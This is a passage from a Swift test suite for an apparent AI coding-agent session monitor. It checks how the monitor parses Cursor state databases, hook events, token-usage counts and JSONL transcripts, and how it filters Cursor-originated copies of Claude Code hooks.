        defer { sqlite3_close(db) }
        #expect(sqlite3_exec(db, "PRAGMA journal_mode=WAL; CREATE TABLE cursorDiskKV (key TEXT UNIQUE ON CONFLICT REPLACE, value BLOB);", nil, nil, nil) == SQLITE_OK)

        func putBytes(_ key: String, _ bytes: [UInt8]) {
            var stmt: OpaquePointer?
            #expect(sqlite3_prepare_v2(db, "INSERT OR REPLACE INTO cursorDiskKV (key, value) VALUES (?, ?);", -1, &stmt, nil) == SQLITE_OK)
            defer { sqlite3_finalize(stmt) }
            let transient = unsafeBitCast(-1, to: sqlite3_destructor_type.self)
            sqlite3_bind_text(stmt, 1, key, -1, transient)
            sqlite3_bind_blob(stmt, 2, bytes, Int32(bytes.count), transient)
            #expect(sqlite3_step(stmt) == SQLITE_DONE)
        }
        func put(_ key: String, _ json: String) { putBytes(key, Array(json.utf8)) }

        let hugeTitle = String(repeating: "x", count: 700)
        put("composerData:b7de98fa", #"{"name":"OthTok project development","status":"completed","contextTokensUsed":174419,"contextTokenLimit":256000,"workspaceIdentifier":{"id":"57c3","uri":{"fsPath":"/Users/artrix/.gemini/antigravity/scratch/OthTok"}}}"#)
        put("composerData:empty-name", #"{"name":"   ","status":"none"}"#)
        put("composerData:huge-title", #"{"name":"\#(hugeTitle)","status":"completed"}"#)
        putBytes("composerData:corrupt", [0xFF, 0x00, 0x7B, 0x41])
        put("composerData:empty-blob", "")

        let index = CursorIndex()
        let first = index.summaries(for: ["corrupt", "empty-blob", "b7de98fa", "empty-name", "huge-title", "missing"], in: dbURL)
        #expect(first["b7de98fa"] == CursorSummary(
            title: "OthTok project development",
            status: "completed",
            contextTokensUsed: 174419,
            contextTokenLimit: 256000,
            workspacePath: "/Users/artrix/.gemini/antigravity/scratch/OthTok"
        ))
        #expect(first["empty-name"]?.title == nil)
        #expect(first["huge-title"]?.title?.hasSuffix("…") == true)
        #expect((first["huge-title"]?.title?.count ?? 0) <= 601)
        #expect(first["corrupt"] == nil)
        #expect(first["empty-blob"] == nil)
        #expect(first["missing"] == nil)

        // Updating a title in WAL mode invalidates the stamp (WAL size/mtime changes).
        put("composerData:b7de98fa", #"{"name":"OthTok v2","status":"completed","contextTokensUsed":200000,"contextTokenLimit":256000}"#)
        let second = index.summaries(for: ["b7de98fa"], in: dbURL)
        #expect(second["b7de98fa"]?.title == "OthTok v2")
        #expect(second["b7de98fa"]?.contextTokensUsed == 200000)
    }

    @Test func cursorMigrationDetectsMoveAgentToRootWithoutFalsePositives() {
        // Real scenario: 87092bd0 in empty-window calls MCP:move_agent_to_root, gets aborted, and
        // b7de98fa starts 6 seconds later in OthTok with an empty resume prompt and the same real title.
        var old = fold([
            cursor("beforeSubmitPrompt", ["conversation_id": .string("87092bd0"), "prompt": .string("你接收OthTok项目的开发")], at: 0),
            cursor("preToolUse", ["conversation_id": .string("87092bd0"), "tool_name": .string("MCP:move_agent_to_root"), "tool_use_id": .string("m1")], at: 100),
            cursor("postToolUse", ["conversation_id": .string("87092bd0"), "tool_name": .string("MCP:move_agent_to_root"), "tool_use_id": .string("m1")], at: 100.5),
            cursor("stop", ["conversation_id": .string("87092bd0"), "status": .string("aborted")], at: 101),
        ])
        old.cwd = "/Users/artrix/.cursor"

        let newer = fold([
            cursor("beforeSubmitPrompt", ["conversation_id": .string("b7de98fa"), "prompt": .string(""), "workspace_roots": .array([.string("/Users/artrix/OthTok")])], at: 106),
        ])

        // Even before state.vscdb titles arrive, differing cwd + empty resume prompt matches.
        let beforeTitles = CursorIndex.migratedPredecessors(among: [old, newer])
        #expect(beforeTitles.count == 1)
        #expect(beforeTitles[0].oldId == old.id)
        #expect(beforeTitles[0].replacedAt == newer.startedAt)

        // An unrelated chat with a real user prompt in another workspace must NOT match before titles load.
        let unrelatedNoTitle = fold([
            cursor("beforeSubmitPrompt", ["conversation_id": .string("u1"), "prompt": .string("fix another repo"), "workspace_roots": .array([.string("/Users/artrix/Other")])], at: 106),
        ])
        #expect(CursorIndex.migratedPredecessors(among: [old, unrelatedNoTitle]).isEmpty)

        // Two aborted move_agent_to_root sessions near each other must NOT mutually dismiss.
        var old2 = fold([
            cursor("beforeSubmitPrompt", ["conversation_id": .string("87092bd1"), "prompt": .string("")], at: 103),
            cursor("preToolUse", ["conversation_id": .string("87092bd1"), "tool_name": .string("MCP:move_agent_to_root"), "tool_use_id": .string("m9")], at: 104),
            cursor("postToolUse", ["conversation_id": .string("87092bd1"), "tool_name": .string("MCP:move_agent_to_root"), "tool_use_id": .string("m9")], at: 104.5),
            cursor("stop", ["conversation_id": .string("87092bd1"), "status": .string("aborted")], at: 105),
        ])
        old2.cwd = "/Users/artrix/Other"
        #expect(CursorIndex.migratedPredecessors(among: [old, old2]).isEmpty)

        // Explicit user restore after migration blocks re-dismissal.
        var restoredOld = old
        restoredOld.restoredAt = t0.addingTimeInterval(120)
        #expect(CursorIndex.migratedPredecessors(among: [restoredOld, newer]).isEmpty)

        // Pinned predecessors must stay on the board.
        #expect(CursorIndex.migratedPredecessors(among: [old, newer], pinned: [old.id]).isEmpty)

        // Matching titles also match even if cwd were the same; differing titles must NOT match.
        var oldTitled = old, newTitled = newer
        oldTitled.peek = TranscriptPeek(title: "OthTok project development")
        newTitled.peek = TranscriptPeek(title: "OthTok project development")
        newTitled.cwd = oldTitled.cwd
        #expect(CursorIndex.migratedPredecessors(among: [oldTitled, newTitled]).count == 1)

        newTitled.peek = TranscriptPeek(title: "Unrelated chat")
        newTitled.cwd = "/Users/artrix/Other"
        #expect(CursorIndex.migratedPredecessors(among: [oldTitled, newTitled]).isEmpty)

        // A session that ran another tool at the same timestamp after move_agent_to_root must NOT be retired.
        let sameTsTool = fold([
            cursor("beforeSubmitPrompt", ["conversation_id": .string("c0"), "prompt": .string("go")], at: 0),
            cursor("preToolUse", ["conversation_id": .string("c0"), "tool_name": .string("MCP:move_agent_to_root"), "tool_use_id": .string("m0")], at: 100),
            cursor("preToolUse", ["conversation_id": .string("c0"), "tool_name": .string("Read"), "tool_use_id": .string("r0")], at: 100),
            cursor("stop", ["conversation_id": .string("c0"), "status": .string("aborted")], at: 101),
        ])
        #expect(CursorIndex.migratedPredecessors(among: [sameTsTool, newer]).isEmpty)

        // A session that ran more tools after move_agent_to_root and completed normally must NOT be retired.
        let continued = fold([
            cursor("beforeSubmitPrompt", ["conversation_id": .string("c1"), "prompt": .string("go")], at: 0),
            cursor("preToolUse", ["conversation_id": .string("c1"), "tool_name": .string("MCP:move_agent_to_root"), "tool_use_id": .string("m2")], at: 100),
            cursor("postToolUse", ["conversation_id": .string("c1"), "tool_name": .string("MCP:move_agent_to_root"), "tool_use_id": .string("m2")], at: 100.5),
            cursor("preToolUse", ["conversation_id": .string("c1"), "tool_name": .string("Read"), "tool_use_id": .string("r1")], at: 101),
            cursor("postToolUse", ["conversation_id": .string("c1"), "tool_name": .string("Read"), "tool_use_id": .string("r1")], at: 102),
            cursor("stop", ["conversation_id": .string("c1"), "status": .string("completed")], at: 103),
        ])
        #expect(CursorIndex.migratedPredecessors(among: [continued, newer]).isEmpty)
    }

    @Test func cursorSpoofedClaudeHooksAreIgnored() throws {
        // Cursor 3.25+ runs ~/.claude/settings.json hooks with `cursor_version` in stdin JSON.
        for (cliEvent, hookEvent) in [("UserPromptSubmit", "beforeSubmitPrompt"),
                                      ("PreToolUse", "PreToolUse"),
                                      ("PostToolUse", "PostToolUse"),
                                      ("Stop", "Stop"),
                                      ("SessionEnd", "SessionEnd")] {
            let env = HookEnvelope(
                agent: .claudeCode,
                event: cliEvent,
                receivedAt: t0,
                payload: .object([
                    "session_id": .string("b7de98fa-48df-487c-b726-e9418cf4e09c"),
                    "hook_event_name": .string(hookEvent),
                    "cursor_version": .string("3.25.9"),
                    "tool_name": .string("Read"),
                ])
            )
            #expect(Normalizer.isCursorSpoofedClaudeHook(agent: env.agent, payload: env.payload))
            #expect(Normalizer.normalize(env).isEmpty)
        }

        // Genuine Claude Code hooks (no `cursor_version`) keep working unchanged.
        let genuine = HookEnvelope(
            agent: .claudeCode,
            event: "PreToolUse",
            receivedAt: t0,
            payload: .object([
                "session_id": .string("real-claude"),
                "hook_event_name": .string("PreToolUse"),
                "tool_name": .string("Read"),
            ])
        )
        #expect(!Normalizer.isCursorSpoofedClaudeHook(agent: genuine.agent, payload: genuine.payload))
        #expect(Normalizer.normalize(genuine).count == 1)

        // End-to-end `yaak hook claude-code` drops Cursor payloads before spooling.
        let fm = FileManager.default
        let candidates = [
            URL(fileURLWithPath: fm.currentDirectoryPath).appendingPathComponent(".build/out/Products/Debug/yaak"),
            URL(fileURLWithPath: fm.currentDirectoryPath).appendingPathComponent(".build/debug/yaak"),
            URL(fileURLWithPath: fm.currentDirectoryPath).appendingPathComponent(".build/arm64-apple-macosx/debug/yaak"),
            URL(fileURLWithPath: fm.currentDirectoryPath).appendingPathComponent(".build/x86_64-apple-macosx/debug/yaak"),
        ]
        if let yaak = candidates.first(where: { fm.isExecutableFile(atPath: $0.path) }) {
            let dir = URL(fileURLWithPath: "/tmp/yaak-cursor-spoof-\(UUID().uuidString.prefix(8))")
            try fm.createDirectory(at: dir, withIntermediateDirectories: true)
            defer { try? fm.removeItem(at: dir) }

            let p = Process()
            p.executableURL = yaak
            p.arguments = ["hook", "claude-code", "PreToolUse"]
            var envVars = ProcessInfo.processInfo.environment
            envVars["YAAK_HOME"] = dir.path
            p.environment = envVars
            let pipe = Pipe()
            p.standardInput = pipe
            p.standardOutput = FileHandle.nullDevice
            p.standardError = FileHandle.nullDevice
            try p.run()
            pipe.fileHandleForWriting.write(Data(#"{"session_id":"b7de98fa","hook_event_name":"PreToolUse","cursor_version":"3.25.9","tool_name":"Read"}"#.utf8))
            try pipe.fileHandleForWriting.close()
            p.waitUntilExit()
            #expect(p.terminationStatus == 0)
            let spooled = (try? fm.contentsOfDirectory(atPath: dir.appendingPathComponent("spool").path)) ?? []
            #expect(spooled.isEmpty)
        }
    }

    @Test func cursorAskQuestionAndPostToolUseFailure() {
        let askInput: JSONValue = .object([
            "title": .string("OthTok 在哪"),
            "questions": .array([
                .object([
                    "id": .string("where"),
                    "prompt": .string("接下来从哪里接？"),
                ])
            ])
        ])
        var s = fold([
            cursor("beforeSubmitPrompt", ["prompt": .string("start")], at: 0),
            cursor("preToolUse", ["tool_name": .string("AskQuestion"), "tool_use_id": .string("q1"), "tool_input": askInput], at: 1),
        ])
        #expect(s.status == .needsInput)
        #expect(s.needsInputMessage == "接下来从哪里接？")

        s = fold([
            cursor("postToolUse", ["tool_name": .string("AskQuestion"), "tool_use_id": .string("q1"), "tool_output": .string("ok")], at: 5),
            cursor("preToolUse", ["tool_name": .string("Shell"), "tool_use_id": .string("sh1")], at: 6),
            cursor("postToolUseFailure", ["tool_name": .string("Shell"), "tool_use_id": .string("sh1"), "error": .object(["message": .string("exit 1")])], at: 7),
        ], into: s)
        #expect(s.status == .running)
        #expect(s.tools.last?.isError == true)
        #expect(s.tools.last?.output == "exit 1")

        // Empty question prompt falls back to AskQuestion title.
        let titleFallback: JSONValue = .object([
            "title": .string("选择部署环境"),
            "questions": .array([.object(["id": .string("env"), "prompt": .string("   ")])]),
        ])
        let s2 = fold([
            cursor("preToolUse", ["tool_name": .string("AskQuestion"), "tool_use_id": .string("q2"), "tool_input": titleFallback], at: 8),
        ], into: s)
        #expect(s2.status == .needsInput)
        #expect(s2.needsInputMessage == "选择部署环境")
    }

    @Test func cursorStopRecordsTokenUsageWithoutDoubleCountingCacheOrDuplicateStops() {
        let running = fold([
            cursor("beforeSubmitPrompt", ["prompt": .string("turn 1")], at: 0),
        ])
        // Turn 1 finishes 12 minutes (> 10m freshSession window) after start: Activity must still count it.
        let s1 = fold([
            cursor("stop", [
                "status": .string("completed"),
                "input_tokens": .number(113_933),
                "output_tokens": .number(797),
                "cache_read_tokens": .number(112_768),
                "cache_write_tokens": .number(0),
            ], at: 720),
        ], into: running)
        #expect(s1.usage?.input == 1165)
        #expect(s1.usage?.output == 797)
        #expect(s1.usage?.cacheRead == 112_768)
        #expect(s1.usage?.cacheWrite == 0)
        #expect(s1.usage?.total == 113_933 + 797)
        let firstRows = Activity.rows(old: running, new: s1, now: t0.addingTimeInterval(720))
        #expect(firstRows.first(where: { $0.kind == .tokens })?.value == Double(1165 + 797))

        // Duplicate stop after turn already ended must not double-count tokens.
        let dup = fold([
            cursor("stop", [
                "status": .string("completed"),
                "input_tokens": .number(113_933),
                "output_tokens": .number(797),
                "cache_read_tokens": .number(112_768),
                "cache_write_tokens": .number(0),
            ], at: 722),
        ], into: s1)
        #expect(dup.usage == s1.usage)

        // Turn 2 accumulates cleanly and Activity.rows reports uncached work delta.
        let s2 = fold([
            cursor("beforeSubmitPrompt", ["prompt": .string("turn 2")], at: 730),
            cursor("stop", [
                "status": .string("completed"),
                "input_tokens": .number(501_330),
                "output_tokens": .number(11_928),
                "cache_read_tokens": .number(476_544),
                "cache_write_tokens": .number(0),
            ], at: 750),
        ], into: dup)
        #expect(s2.usage?.input == 1165 + 24_786)
        #expect(s2.usage?.output == 797 + 11_928)
        #expect(s2.usage?.cacheRead == 112_768 + 476_544)
        let rows = Activity.rows(old: dup, new: s2, now: t0.addingTimeInterval(750))
        #expect(rows.first(where: { $0.kind == .tokens })?.value == Double(24_786 + 11_928))

        // Exclusive Anthropic reporting (`input_tokens < cache_read_tokens`) keeps `input_tokens` intact.
        let anthropic = fold([
            cursor("beforeSubmitPrompt", ["conversation_id": .string("anth-1"), "prompt": .string("hi")], at: 0),
            cursor("stop", [
                "conversation_id": .string("anth-1"),
                "status": .string("completed"),
                "input_tokens": .number(500),
                "output_tokens": .number(200),
                "cache_read_tokens": .number(100_000),
                "cache_write_tokens": .number(3_000),
            ], at: 5),
        ])
        #expect(anthropic.usage?.input == 500)
        #expect(anthropic.usage?.output == 200)
        #expect(anthropic.usage?.cacheRead == 100_000)
        #expect(anthropic.usage?.cacheWrite == 3_000)

        // Duplicate stop on a session with no recorded turns must not double-count.
        let midTurn = fold([
            cursor("stop", [
                "conversation_id": .string("mid-1"),
                "status": .string("completed"),
                "input_tokens": .number(1_000),
                "output_tokens": .number(250),
                "cache_read_tokens": .number(0),
                "cache_write_tokens": .number(0),
            ], at: 5),
        ])
        let midTurnDup = fold([
            cursor("stop", [
                "conversation_id": .string("mid-1"),
                "status": .string("completed"),
                "input_tokens": .number(1_000),
                "output_tokens": .number(250),
                "cache_read_tokens": .number(0),
                "cache_write_tokens": .number(0),
            ], at: 6),
        ], into: midTurn)
        #expect(midTurnDup.usage == midTurn.usage)
    }

    @Test func transcriptPeekParsesCursorJSONLAndUnwrapsUserQuery() {
        let jsonl = """
        {"role":"user","message":{"content":[{"type":"text","text":"<timestamp>Wed Dec 2</timestamp>\\n<user_query>\\nVLM 的打标签多做一些\\n</user_query>"}]}}
        {"role":"assistant","message":{"content":[{"type":"tool_use","name":"Read","input":{}}]}}
        {"role":"assistant","message":{"content":[{"type":"text","text":"全库分组不准是因为 Stage 4 特征维度不同。"}]}}
        {"type":"turn_ended","status":"success"}
        """
        let peek = TranscriptPeek.parse(Data(jsonl.utf8), readTitles: false)
        #expect(peek?.lastPrompt == "VLM 的打标签多做一些")
        #expect(peek?.lastReply == "全库分组不准是因为 Stage 4 特征维度不同。")
        #expect(peek?.title == nil)

        // New user prompt after previous reply must not carry the older turn's reply forward.
        let nextTurn = jsonl + "\n" + #"{"role":"user","message":{"content":[{"type":"text","text":"<timestamp>Wed Dec 2</timestamp>\n<user_query>\n继续分析\n</user_query>"}]}}"#
        let peek2 = TranscriptPeek.parse(Data(nextTurn.utf8), readTitles: false)
        #expect(peek2?.lastPrompt == "继续分析")
        #expect(peek2?.lastReply == nil)

        // Earlier `<user_query>` inside `<attached_files>` must not swallow the real trailing `<user_query>`.
        let attached = #"{"role":"user","message":{"content":[{"type":"text","text":"<attached_files>\n<user_query>stale</user_query>\n</attached_files>\n<user_query>\nReal prompt\n</user_query>"}]}}"#
        #expect(TranscriptPeek.parse(Data(attached.utf8), readTitles: false)?.lastPrompt == "Real prompt")

        // Nested literal `<user_query>` mentioned inside the user's own prompt stays intact.
        let nested = #"{"role":"user","message":{"content":[{"type":"text","text":"<user_query>\nFix <user_query>tag</user_query> parsing\n</user_query>"}]}}"#
        #expect(TranscriptPeek.parse(Data(nested.utf8), readTitles: false)?.lastPrompt == "Fix <user_query>tag</user_query> parsing")

        // Claude Code user prompt mentioning `<user_query>` is NOT unwrapped.
        let claudeLiteral = #"{"type":"user","message":{"content":"Check why <user_query>foo</user_query> broke"}}"#
        #expect(TranscriptPeek.parse(Data(claudeLiteral.utf8))?.lastPrompt == "Check why <user_query>foo</user_query> broke")

        // Claude Code <task-notification> user lines (without <user_query>) remain ignored.
        let claudeNotice = #"{"type":"user","message":{"content":"<task-notification>done</task-notification>"}}"#
        #expect(TranscriptPeek.parse(Data(claudeNotice.utf8)) == nil)
    }
}
